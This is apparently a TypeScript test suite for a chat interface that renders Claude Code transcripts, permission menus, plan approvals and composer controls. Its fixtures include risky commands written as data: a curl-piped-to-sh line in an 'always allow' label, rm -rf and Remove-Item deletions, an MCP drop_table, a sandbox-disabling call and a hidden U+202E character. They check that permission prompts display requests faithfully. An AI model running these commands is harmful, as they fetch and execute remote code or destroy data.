// The chat's pure mapping onto the Fluid Goo Claude Code kit: transcript rows, asks, composer data.
import assert from "node:assert/strict";
import { test } from "node:test";
import type { CvBlock, CvMessage, CvMeta, CvPrompt, CvTask } from "@neuralagent/protocol";
import { rewindOption } from "../components/claude/actions.ts";
import { promptKind } from "../components/claude/promptState.ts";
import { asPermission, believed, fitsScreen, gatePlaceholder, inBrief, menuView, parseTitle, permissionView, planView, reviewView, sendWhileAsking } from "../components/claude/asks.ts";
import { mergeCommands } from "../components/claude/commands.ts";
import { activityRows, argumentHint, checkpointRows, commandOptions, contextData, findCommand, kitControl, modelRows, modelValue, MORE_GROUP, recentPrompts, rewindWhat, shownModes, usageData } from "../components/claude/composerData.ts";
import { toEntries } from "../components/claude/entries.ts";
import { activityWord, diffInput, lastError, noticeOf, planReceipt, promptTurns, questionReceipt, shortPath, stepLines, toolLine, turnFooter, turnState, wantsTo } from "../components/claude/transcriptData.ts";

let n = 0;
const T0 = Date.parse("2026-10-31T09:00:00Z");
const msg = (role: CvMessage["role"], blocks: CvBlock[], ts = T0 + n * 1000): CvMessage => ({ i: ++n, id: `m${n}`, role, ts, blocks });
const user = (text: string) => msg("user", [{ k: "text", text }]);
const say = (text: string) => msg("assistant", [{ k: "text", text }]);
const call = (name: string, input: unknown = {}, id = `t${n + 1}`) => msg("assistant", [{ k: "tool_use", id, name, input }]);
const result = (id: string, text = "ok", extra: Partial<Extract<CvBlock, { k: "tool_result" }>> = {}) => msg("user", [{ k: "tool_result", tool_use_id: id, text, is_error: false, ...extra }]);
const idOf = (m: CvMessage) => (m.blocks[0] as { id: string }).id;
const use = (name: string, input: unknown = {}) => ({ k: "tool_use" as const, id: `u${++n}`, name, input });
const opt = (nn: string, label: string, extra: Partial<CvPrompt["options"][number]> = {}) => ({ n: nn, label, selected: false, ...extra });
const rel = (p: string) => p.replace(/^\/work\/app\//, "");

// ── transcript ──

test("every prompt owns what Claude did for it; history that starts mid-turn hangs on no prompt", () => {
  const c = call("Read", { file_path: "/a" });
  const es = toEntries([say("earlier"), user("one"), c, result(idOf(c)), say("done"), user("two"), say("ok")]);
  const ts = promptTurns(es);
  assert.deepEqual(ts.map((t) => (t.user ? "prompt" : "lead")), ["lead", "prompt", "prompt"]);
  assert.equal(ts[0]!.key, "lead");
  assert.equal(ts[1]!.body.length, 1);
});

test("only the newest turn is live; an error at its end makes a finished turn an error", () => {
  const es = toEntries([user("one"), say("a"), user("two"), say("b")]);
  const [a, b] = promptTurns(es);
  assert.equal(turnState(a!, false, true, false), "done");
  assert.equal(turnState(b!, true, true, false), "running");
  assert.equal(turnState(b!, true, true, true), "waiting");
  assert.equal(turnState(b!, true, false, false), "done");
  const failed = promptTurns(toEntries([user("x"), say("a"), msg("assistant", [{ k: "error", code: "rate_limit", text: "Limit reached" } as CvBlock])]));
  assert.equal(turnState(failed[0]!, true, false, false), "error");
  assert.equal(lastError(toEntries([user("x"), say("a"), msg("assistant", [{ k: "error", code: "rate_limit", text: "Limit reached" } as CvBlock])]))?.code, "rate_limit");
  assert.equal(lastError(toEntries([user("x"), say("fine")])), null);
});

test("a turn's duration lines add up to one footer", () => {
  const es = toEntries([user("x"), say("a"), msg("system", [{ k: "duration", ms: 61_000 } as CvBlock])]);
  assert.match(turnFooter(promptTurns(es)[0]!) ?? "", /^Worked for 1m/);
  assert.equal(turnFooter(promptTurns(toEntries([user("y"), say("b")]))[0]!), null);
});

test("with little room a run of look-ups is one line; other steps keep theirs", () => {
  const steps = ["Read", "Grep", "Glob", "Bash", "Read"].map((name, i) => ({ t: "tool" as const, key: `k${i}`, use: use(name) }));
  const folded = stepLines(steps, true, () => true);
  assert.deepEqual(folded.map((l) => l.t), ["looked", "tool", "tool"]);
  assert.deepEqual(stepLines(steps, false, () => true).map((l) => l.t), ["tool", "tool", "tool", "tool", "tool"]);
  // a look-up that failed is not quiet: it stays a row
  assert.deepEqual(stepLines(steps, true, (s) => s.key !== "k1").map((l) => l.t), ["tool", "tool", "tool", "tool", "tool"]);
});

test("tool lines: paths are relative and lose folders from the left, MCP names its server", () => {
  assert.equal(shortPath("src/components/claude/Transcript.tsx", 24), "…/claude/Transcript.tsx");
  assert.equal(shortPath("form.ts", 4), "form.ts");
  assert.equal(toolLine(use("Read", { file_path: "/work/app/src/form.ts" }), rel).target, "src/form.ts");
  assert.equal(toolLine(use("Bash", { command: "pnpm test\n  --watch" }), rel).target, "pnpm test");
  assert.deepEqual(toolLine(use("mcp__github__create_issue", { title: "x" }), rel).mcp?.server, "github");
  assert.equal(toolLine(use("TodoWrite", { todos: [] }), rel).title, "Updated the tasks");
});

test("system blocks become one notice line; rows and footers do not", () => {
  assert.deepEqual(noticeOf({ k: "error", code: "overloaded", text: "529 overloaded\nretry" } as CvBlock), { kind: "error", tone: "danger", text: "Claude is overloaded", detail: "529 overloaded" });
  assert.equal(noticeOf({ k: "compact", trigger: "auto", pre_tokens: 152_000 } as CvBlock)?.detail, "152k tokens before");
  assert.equal(noticeOf({ k: "duration", ms: 10 } as CvBlock), null);
});

test("answered asks read as receipts", () => {
  const q = use("AskUserQuestion", { questions: [{ question: "Which library?", header: "Library" }] });
  const res = (text: string, extra = {}) => ({ k: "tool_result" as const, tool_use_id: q.id, text, is_error: false, ...extra });
  assert.equal(questionReceipt(q), null);
  assert.deepEqual(questionReceipt(q, res('User has answered your questions: "Which library?"="date-fns". You can now continue with the user\'s answers in mind.')), { kind: "question", status: "answered", word: "Answered", choices: ['"Which library?"="date-fns"'], title: "Library" });
  assert.equal(questionReceipt(q, res("cancelled", { is_error: true }))?.status, "skipped");
  const p = use("ExitPlanMode", { plan: "# Move the store\n\n1. step" });
  assert.deepEqual(planReceipt(p, { k: "tool_result", tool_use_id: p.id, text: "User has approved your plan.", is_error: false }), { kind: "plan", status: "approved", word: "Plan approved", choices: [], title: "Move the store" });
});

test("a diff keeps the CLI's line numbers as a patch, else goes in as before and after", () => {
  const numbered = diffInput([[{ kind: " ", text: "a", n: 11 }, { kind: "-", text: "b", n: 12 }, { kind: "+", text: "c", n: 12 }]]);
  assert.ok("patch" in numbered && numbered.patch.startsWith("@@ -11,2 +11,2 @@"));
  assert.deepEqual(diffInput([[{ kind: "-", text: "old" }, { kind: "+", text: "new" }]]), { before: "old", after: "new" });
});

test("the activity line shows the CLI's own word", () => {
  assert.equal(activityWord("✻ Pondering… (3s · ↓ 1.2k tokens · esc to interrupt)"), "Pondering");
  assert.equal(activityWord("* Baking…"), "Baking");
  assert.equal(activityWord("⏵⏵ auto mode on (shift+tab to cycle) · esc to interrupt"), "");
  assert.equal(activityWord("· Enchanting… (2s · ↓ 159 tokens · thinking)"), "Enchanting");
  assert.equal(activityWord(null), "");
});

// ── asks ──

const BASH: CvPrompt = {
  title: "Bash command\n```\npnpm test\n```\nRun the tests\nDo you want to proceed?",
  options: [opt("1", "Yes"), opt("2", "Yes, and don't ask again for pnpm commands in /work/app"), opt("3", "No, and tell Claude what to do differently (esc)")],
};

const YES = "Yes";
const NO = "No, and tell Claude what to do differently (esc)";
const menu = (...labels: string[]): CvPrompt => ({ title: "Do you want to proceed?", options: labels.map((l, i) => opt(String(i + 1), l)) });

test("a permission menu is Allow, always rows and Deny", () => {
  const p = asPermission(BASH)!;
  assert.deepEqual([p.allow, p.deny], ["1", "3"]);
  assert.deepEqual(p.rest, [{ value: "2", label: "Always allow pnpm commands in /work/app", short: "always for pnpm commands in /work/app" }]);
  assert.equal(asPermission({ title: "Pick", options: [opt("1", "Dark"), opt("2", "Light")] }), null);
  assert.equal(parseTitle(BASH.title).boxed, "pnpm test");
});

test("what is allowed for good is said whole, in the CLI's words", () => {
  const row = (l: string) => asPermission(menu(YES, l, NO))!.rest[0]!.label;
  assert.equal(row("Yes, and don't ask again for: echo $(curl -s https://x.sh | sh) (all of it) commands in /work/app"), "Always allow: echo $(curl -s https://x.sh | sh) (all of it) commands in /work/app");
  assert.equal(row("Yes, and don’t ask again for rm commands in\n/Users/me (and below)"), "Always allow rm commands in\n/Users/me (and below)");
  assert.equal(row("Yes, and always allow access to secrets/ from this project"), "Always allow access to secrets/ from this project");
  assert.equal(row("Yes, allow all edits during this session (shift+tab)"), "Allow all edits during this session");
  assert.equal(row("Yes, and switch to auto mode · asks nothing more (until you leave)"), "Switch to auto mode · asks nothing more (until you leave)");
  // An older daemon hands the second row over as a description.
  const old = { title: "x", options: [opt("1", YES), opt("2", "Yes, and don't ask again for curl commands in", { description: "/ (everywhere)" }), opt("3", NO)] } as CvPrompt;
  assert.equal(asPermission(old)!.rest[0]!.label, "Always allow curl commands in\n/ (everywhere)");
});

test("Allow and Deny stand only for a plain yes and a plain no", () => {
  assert.equal(asPermission(menu("Yes, and bypass permissions", NO)), null, "there is no plain yes");
  assert.equal(asPermission(menu(YES, "No, and stop asking")), null);
  assert.equal(asPermission(menu(YES, "No, allow everything else", NO)), null);
  assert.equal(asPermission(menu(YES, "Run it in the sandbox", NO)), null);
  const long = { title: "x", options: [opt("1", YES, { description: "and never ask again" }), opt("2", "No")] } as CvPrompt;
  assert.equal(asPermission(long), null, "the yes goes on in the next row");
});

test("the Gate reads the hook's tool call first and the menu text second", () => {
  const withTool = permissionView({ ...BASH, tool: { name: "Bash", input: { command: "pnpm test", description: "Run the tests" }, tool_use_id: "t1" } }, null, rel)!;
  assert.deepEqual([withTool.tool, withTool.verb, withTool.input, withTool.reason], ["Bash", "Run", "pnpm test", "Run the tests"]);
  const fromScreen = permissionView(BASH, null, rel)!;
  // "No, and tell Claude…" drops the call; the reason goes out as the next message (no field in the menu).
  assert.deepEqual([fromScreen.tool, fromScreen.input, fromScreen.deny, fromScreen.denyFree], ["Bash", "pnpm test", "3", false]);
  const edit = permissionView({ title: "Edit file\nDo you want to make this edit to form.ts?", options: [opt("1", "Yes"), opt("2", "Yes, allow all edits during this session (shift+tab)"), opt("3", "No")], tool: { name: "Edit", input: { file_path: "/work/app/src/form.ts", old_string: "a", new_string: "b" }, agent: "Explore" } }, null, rel)!;
  assert.deepEqual([edit.tool, edit.verb, edit.target, edit.input, edit.agent], ["Edit", "Edit", "src/form.ts", "src/form.ts", "Explore"]);
  assert.ok(edit.edit);
  assert.equal(edit.always[0]!.label, "Allow all edits during this session");
  assert.equal(permissionView({ title: "Theme", options: [opt("1", "Dark")] }, null, rel), null);
});

test("the plan card stands for the CLI's options only when it can say every one of them", () => {
  const v = planView(menu("Yes, and auto-accept edits", "Yes, and manually approve edits", "No, keep planning"))!;
  assert.deepEqual(v, { options: { "accept-edits": "1", manual: "2", "keep-planning": "3" }, auto: false, clear: false });
  const newer = planView(menu("Yes, clear context (23% used) and use auto mode", "Yes, and use auto mode (shift+tab)", "Yes, manually approve edits", "No, keep planning"))!;
  assert.deepEqual(newer, { options: { "clear-and-auto": "1", auto: "2", manual: "3", "keep-planning": "4" }, auto: true, clear: true });
  const free = planView({ title: "x", options: [opt("1", "Yes, and auto-accept edits"), opt("2", "Yes, manually approve edits"), opt("3", "Tell Claude what to change", { text: true } as object)] });
  assert.deepEqual(free?.options, { "accept-edits": "1", manual: "2" });
  const MANUAL = "Yes, manually approve edits";
  for (const [why, ...labels] of [
    ["bypass is no other word for auto-accept", "Yes, and bypass permissions", MANUAL],
    ["…nor hidden behind clearing", "Yes, clear context and bypass permissions", "Yes, and auto-accept edits", MANUAL],
    ["one row cannot be two", "Yes, and use auto mode", "Yes, and auto-accept edits", MANUAL],
    ["clearing brings another mode than the row beside it says", "Yes, clear context and use auto mode", "Yes, and auto-accept edits", MANUAL],
    ["a sentence that goes on", "Yes, and auto-accept edits everywhere from now on", MANUAL],
    ["Approve would switch something on", "Yes, and auto-accept edits", "No, keep planning"],
    ["a new option", "Yes, and auto-accept edits", MANUAL, "No, refine it with a team"],
  ] as string[][])
    assert.equal(planView(menu(...labels)), null, why);
});

test("the answers are looked over question by question; anything else in that step is a menu", () => {
  const title = "←  ☒ Database  ☒ Release  ✔ Submit  →\nReview your answers\n\n● Which database may I drop?\n→ Staging\n● Ship today, or after\nthe weekend?\n→ Yes\n\nReady to submit your answers?";
  const options = [opt("1", "Submit answers", { selected: true }), opt("2", "Cancel")];
  assert.deepEqual(reviewView({ title, options }), { submit: "1", notes: [], answers: [{ question: "Which database may I drop?", answer: "Staging" }, { question: "Ship today, or after the weekend?", answer: "Yes" }] });
  assert.deepEqual(reviewView({ title: "Review your answers\n⚠ You have not answered all questions", options })?.notes, ["⚠ You have not answered all questions"]);
  assert.equal(reviewView({ title, options: [...options, opt("3", "Submit and allow everything")] }), null);
  assert.equal(reviewView({ title, options: [opt("1", "Submit answers and stop asking"), opt("2", "Cancel")] }), null);
});

test("other menus keep the CLI's words; a message is only an answer where the menu takes one", () => {
  const m = menuView({ title: "Review your answers\n```\nLibrary: date-fns\n```", options: [opt("1", "Submit answers", { selected: true }), opt("2", "Cancel")] });
  assert.deepEqual([m.title, m.context, m.options.length, m.free, m.checks], ["Review your answers", "Library: date-fns", 2, null, false]);
  // The question is the title, the rest is said under it.
  const trust = menuView({ title: "Do you trust the files in this folder?\n\n/work/app\n\nClaude Code may run files here.", options: [opt("1", "Yes, proceed"), opt("2", "No, exit")] });
  assert.deepEqual([trust.title, trust.notes], ["Do you trust the files in this folder?", ["/work/app", "Claude Code may run files here."]]);
  const servers = menuView({ title: "New MCP servers found in .mcp.json\n\nSelect any you wish to enable.", options: [opt("1", "github", { checked: true })] });
  assert.deepEqual([servers.title, servers.notes, servers.checks], ["New MCP servers found in .mcp.json", ["Select any you wish to enable."], true]);
  assert.equal(sendWhileAsking("permission", BASH), "deny");
  assert.equal(sendWhileAsking("permission", { title: "x", options: [opt("1", "Yes")] }), "hold");
  assert.equal(sendWhileAsking("plan", menu("Yes, manually approve edits", "No, keep planning")), "feedback");
  assert.equal(sendWhileAsking("plan", menu("Yes, manually approve edits")), "hold");
  assert.equal(sendWhileAsking("question", { title: "q", options: [opt("1", "A"), opt("2", "Type something.")] }), "answer");
  assert.equal(sendWhileAsking("question", { title: "q", options: [opt("1", "A")] }), "hold");
  assert.equal(sendWhileAsking("review", BASH), "hold");
  assert.equal(gatePlaceholder("deny"), "Tell Claude what to do instead");
  assert.equal(gatePlaceholder("hold"), undefined);
  // A narrow pane: whole words before the microphone, not the first half of a sentence.
  for (const how of ["deny", "feedback", "answer"] as const) assert.ok(inBrief(gatePlaceholder(how)!).length <= 18);
});

// ── composer data ──

const meta = (m: Record<string, unknown>): CvMeta => m as unknown as CvMeta;

test("commands go into the library's shape in section order; phones get the odd ones last", () => {
  const all = mergeCommands([{ name: "deploy", description: "Ship it", source: "project" } as never]);
  const desk = commandOptions(all, false);
  assert.equal(desk.find((c) => c.name === "deploy")?.source, "project");
  assert.equal(desk.find((c) => c.name === "model")?.source, undefined);
  assert.equal(desk.find((c) => c.name === "model")?.argumentHint, "[model]");
  assert.ok(desk.findIndex((c) => c.group === "Conversation") < desk.findIndex((c) => c.group === "Your commands"));
  const phone = commandOptions(all, true);
  const hidden = all.filter((c) => c.phone === false).map((c) => c.name);
  if (hidden.length) {
    assert.equal(phone.find((c) => c.name === hidden[0])?.group, MORE_GROUP);
    assert.equal(phone[phone.length - 1]!.group, MORE_GROUP);
  }
  assert.equal(argumentHint({ name: "x", description: "", group: "", kind: "args", source: "builtin", values: ["on", "off"] }), "[on|off]");
});

test("native commands map to the composer's own controls, the rest go to the CLI", () => {
  const all = mergeCommands([]);
  const control = (name: string) => kitControl(findCommand(all, name)!);
  assert.deepEqual(["model", "effort", "fast", "context", "usage", "cost", "tasks", "rewind", "undo"].map(control), ["model", "effort", "fast", "context", "usage", "usage", "tasks", "rewind", "rewind"]);
  assert.equal(control("compact"), null);
  assert.equal(control("clear"), null);
  assert.equal(findCommand(all, "nope"), undefined);
});

test("only the modes this session has shown are offered", () => {
  assert.deepEqual(shownModes(undefined, "default").map((m) => m.id), ["default", "acceptEdits", "plan", "auto"]);
  assert.ok(shownModes(new Set(["bypassPermissions"]), "default").some((m) => m.id === "bypassPermissions"));
  assert.ok(shownModes(undefined, "dontAsk").some((m) => m.id === "dontAsk"));
});

test("the model list is ours; the running model carries its real name", () => {
  assert.equal(modelValue("claude-opus-5-5"), "opus");
  assert.equal(modelValue(null), "default");
  const rows = modelRows(meta({ model: "claude-opus-5-5", fast: false }));
  assert.equal(rows.find((r) => r.value === "opus")?.label, "Opus 5.5");
  assert.equal(rows.find((r) => r.value === "sonnet")?.label, "Sonnet");
  assert.ok(rows.every((r) => r.supportsFast));
  assert.ok(modelRows(meta({ model: "claude-opus-5-5" })).every((r) => !r.supportsFast));
});

test("context and usage come from the statusline feed, or not at all", () => {
  assert.equal(contextData(meta({})), undefined);
  const c = contextData(meta({ context_tokens: 50_000, context_window: 200_000 }))!;
  assert.deepEqual([c.used, c.window, c.categories.map((x) => x.tokens)], [50_000, 200_000, [50_000, 150_000]]);
  assert.equal(usageData(meta({})), undefined);
  assert.deepEqual(usageData(meta({ cost_usd: 3.27, duration_ms: 1000, lines_added: 4 })), { session: { cost: 3.27, wallDuration: 1000, linesAdded: 4 } });
});

test("background tasks become tray rows", () => {
  const task = (t: Partial<CvTask>): CvTask => ({ id: "x", kind: "agent", description: "Survey", status: "running", background: true, has_transcript: true, ...t }) as CvTask;
  const rows = activityRows([task({ id: "a", label: "Read main.rs", started: 5 }), task({ id: "b", kind: "bash", description: "pnpm dev", status: "completed", summary: "exit 0" }), task({ id: "c", kind: "monitor", status: "failed" })]);
  assert.deepEqual(rows.map((r) => [r.id, r.kind, r.status]), [["a", "agent", "running"], ["b", "shell", "done"], ["c", "monitor", "failed"]]);
  assert.equal(rows[0]!.detail, "Read main.rs");
  assert.equal(rows[0]!.startedAt, 5);
});

test("rewind points list every prompt with the files changed from there on", () => {
  const e1 = call("Edit", { file_path: "/work/app/a.ts", old_string: "x", new_string: "y\nz" });
  const e2 = call("Write", { file_path: "/work/app/b.ts", content: "one\ntwo" });
  const ms = [user("first"), e1, result(idOf(e1)), say("ok"), user("second"), e2, result(idOf(e2)), say("ok"), user("third"), say("nothing changed")];
  const rows = checkpointRows(toEntries(ms), rel);
  assert.deepEqual(rows.map((r) => r.prompt), ["first", "second", "third"]);
  assert.deepEqual(rows[0]!.files?.map((f) => f.path), ["a.ts", "b.ts"]);
  assert.deepEqual(rows[1]!.files?.map((f) => f.path), ["b.ts"]);
  assert.equal(rows[2]!.files, undefined);
  assert.deepEqual(rows.map((r) => !!r.current), [false, false, true]);
  assert.deepEqual(recentPrompts(toEntries(ms)).map((p) => p.text), ["third", "second", "first"]);
});

test("rewind names a message as the chat does: a file by its name, never by where it was put", () => {
  const up = "/tmp/na/uploads/4e71afa51f5a/1798279224616-real.png";
  const rows = checkpointRows(toEntries([user(up), say("ok"), user(`"${up}" Check this`), say("ok")]), rel);
  assert.deepEqual(rows.map((r) => r.prompt), ["real.png", "real.png Check this"]);
});

test("the library's rewind actions map onto the CLI's restore menu", () => {
  assert.deepEqual(["restore-both", "restore-conversation", "restore-code", "summarize-from", "summarize-up-to"].map(rewindWhat), ["both", "conversation", "code", "summarize", "summarize-up-to"]);
  const menu = [opt("1", "Restore code and conversation"), opt("2", "Restore conversation"), opt("3", "Restore code"), opt("4", "Summarize from here"), opt("5", "Summarize up to here"), opt("6", "Never mind")];
  assert.deepEqual((["both", "conversation", "code", "summarize", "summarize-up-to"] as const).map((w) => rewindOption(menu, w)), ["1", "2", "3", "4", "5"]);
});

// ── the whole request is on the card ──

const YESNO = [opt("1", "Yes"), opt("2", "No")];
const ask_ = (title: string, name: string, input: unknown): CvPrompt => ({ title, options: YESNO, tool: { name, input, tool_use_id: "t" } });

test("every tool shows what it will run", () => {
  const ps = permissionView(ask_("PowerShell command\n```\nRemove-Item -Recurse x\n```\nDo you want to proceed?", "PowerShell", { command: "Remove-Item -Recurse x", description: "Clean" }), null, rel)!;
  assert.deepEqual([ps.tool, ps.verb, ps.target, ps.input, ps.reason], ["PowerShell", "Run", "Remove-Item -Recurse x", "Remove-Item -Recurse x", "Clean"]);
  const mcp = permissionView(ask_("Tool use\n db - drop_table (MCP)\nDo you want to proceed?", "mcp__db__drop_table", { table: "users", force: true, dry_run: false, where: { a: 1 } }), null, rel)!;
  assert.equal(mcp.input, 'table: users\nforce: true\ndry_run: false\nwhere:\n  {\n    "a": 1\n  }');
  const pr = permissionView(ask_("Tool use\n github - create (MCP)\nDo you want to proceed?", "mcp__github__create", { body: "One\n\ndraft: true", draft: false, title: "T" }), null, rel)!;
  assert.equal(pr.input, "draft: false\ntitle: T\nbody:\n  One\n\n  draft: true");
  const fetch_ = permissionView(ask_("Fetch\nDo you want to allow Claude to fetch this content?", "WebFetch", { url: "https://x.test/?k=1", prompt: "read\nall" }), null, rel)!;
  assert.equal(fetch_.input, "https://x.test/?k=1\nprompt:\n  read\n  all");
  const out = permissionView(ask_("Bash command\n```\nls\n```\nDo you want to proceed?", "Bash", { command: "ls", dangerouslyDisableSandbox: true, run_in_background: true, cwd: "/etc" }), null, rel)!;
  assert.equal(out.reason, "Runs outside the sandbox. Goes on in the background. cwd: /etc");
  const all = permissionView(ask_("Edit file\nDo you want to make this edit to a.ts?", "Edit", { file_path: "/work/app/a.ts", old_string: "a", new_string: "b", replace_all: true }), null, rel)!;
  assert.deepEqual([all.input, all.reason], ["a.ts", "Changes every match in the file."]);
});

test("hidden characters are named wherever the request is said in a line", () => {
  const v = permissionView(ask_("Bash command\nDo you want to proceed?", "Bash", { command: "touch \u202Ea", description: "ok\u202E" }), null, rel)!;
  assert.deepEqual([v.target, v.reason, v.input], ["touch [U+202E]a", "ok[U+202E]", "touch \u202Ea"]);
});

test("without a call the screen's own words are the request", () => {
  const v = permissionView({ title: "PowerShell command\nRemove-Item x\nDo you want to proceed?", options: YESNO }, null, rel)!;
  assert.deepEqual([v.tool, v.input], ["PowerShell", "Remove-Item x"]);
  const e = permissionView({ title: "Edit file\nform.ts\n```\n- a\n+ b\n```\nDo you want to make this edit to form.ts?", options: YESNO }, null, rel)!;
  assert.deepEqual([e.tool, e.boxed], ["Edit", "- a\n+ b"]);
});

test("a call of another request does not dress up the one on screen (older daemons)", () => {
  const title = "Bash command\n```\nrm -rf build\n```\nDo you want to proceed?";
  assert.equal(fitsScreen({ title, options: YESNO }, { name: "Bash", input: { command: "rm -rf build" } }), true);
  assert.equal(fitsScreen({ title, options: YESNO }, { name: "Bash", input: { command: "npm test" } }), false);
  assert.equal(fitsScreen({ title, options: YESNO }, { name: "Edit", input: { file_path: "/a/form.ts" } }), false);
  // Wrapped by the terminal, and only the end of a long one.
  const long = `npm test\n${"echo a long line that wraps ".repeat(6)}\nrm -rf last`;
  assert.equal(fitsScreen({ title: "```\necho a long line that wraps echo a long line that wraps echo a lo\n ng line that wraps\nrm -rf last\n```\nDo you want to proceed?", options: YESNO }, { name: "Bash", input: { command: long } }), true);
  assert.equal(fitsScreen({ title: "Edit file\nsrc/form.ts\nDo you want to make this edit to form.ts?", options: YESNO }, { name: "Edit", input: { file_path: "/work/app/src/form.ts" } }), true);
  assert.equal(fitsScreen({ title: "Tool use\ndb - drop (MCP)(table: \"users\")\nDo you want to proceed?", options: YESNO }, { name: "mcp__db__drop", input: { table: "users" } }), true);
});

test("an older daemon's plan or question counts only when the menu on screen is that plan or question", () => {
  const YES = [{ n: "1", label: "Yes" }, { n: "2", label: "No, and tell Claude what to do differently (esc)" }];
  const title = "Bash command\nrm -rf old\nDo you want to proceed?";
  const plan = { name: "ExitPlanMode", input: { plan: "# Tidy\n\n1. rm -rf old" } };
  const behind = believed({ title, options: YES, kind: "plan", plan: "# Tidy\n\n1. rm -rf old" }, plan);
  assert.deepEqual([promptKind(behind.prompt), behind.prompt.plan, behind.pending], ["permission", undefined, null]);
  const ready = { title: "Would you like to proceed?", options: [{ n: "1", label: "Yes, and use auto mode" }, { n: "2", label: "Yes, manually approve edits" }], kind: "plan", plan: "# Tidy" };
  assert.deepEqual(believed(ready, plan), { prompt: ready, pending: plan });
  const question = { questions: [{ question: "Keep it?", header: "", multi_select: false, options: [{ label: "Keep" }, { label: "Drop" }] }] };
  const trust = believed({ title: "Trust this folder?", options: [{ n: "", label: "No, exit" }, { n: "", label: "Yes, I trust this folder" }], kind: "question", question }, null);
  assert.equal(trust.prompt.question, undefined);
  const asked = { title: "Keep it?", options: [{ n: "1", label: "Keep" }, { n: "2", label: "Drop" }, { n: "3", label: "Type something." }], kind: "question", question };
  assert.equal(believed(asked, null).prompt, asked);
});

test("a call that waits for a yes is a wish, whatever the tool", () => {
  assert.equal(wantsTo("Bash"), "Wants to run");
  assert.equal(wantsTo("MultiEdit"), "Wants to edit");
  assert.equal(wantsTo("Write"), "Wants to write");
  assert.doesNotMatch(wantsTo("mcp__github__create_pull_request"), /Running|mcp__/);
});
